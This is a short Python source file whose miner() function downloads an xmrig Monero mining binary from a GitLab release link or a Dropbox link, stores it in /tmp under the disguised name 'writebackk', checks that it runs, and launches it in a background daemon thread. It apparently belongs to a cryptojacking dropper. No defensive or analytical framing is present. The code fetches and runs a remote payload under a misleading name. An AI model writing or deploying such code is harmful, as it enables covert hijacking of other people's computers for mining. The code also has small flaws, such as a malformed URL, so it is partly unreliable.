from exec import uname
from exec import raw
from exec import exec_vk
from proc import proc

import threading , os , subprocess , re


def miner():



    pc = proc()    
    if pc == 'ok':
      print('witebackk em execucao')
      return



    ret_os = os.system('ls /tmp/writebackk')
    if ret_os == 0:
      print('writebackk ja ta abaixado')
     
      
      t = threading.Thread(target=exec_vk, daemon=True)
      t.start()
      return
    


    archName = uname()
    if archName == "amd_64":

        raw("hhttps://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static")
      
       
        v = subprocess.getoutput('cd /tmp ; ./writebackk -V')
        r = re.search('libuv', v)
        if (r):
         rr = re.search('hwloc', v)
         t = threading.Thread(target=exec_vk, daemon=True)
         t.start()

        

        else:


          print('writebackk not  down')  

          raw("https://www.dropbox.com/scl/fi/gowisyv48mg2stbq5zuiw/xmrig?rlkey=birs6p8l3k5gpypqqasnjtmlp&st=vmshs344&dl=1")
            









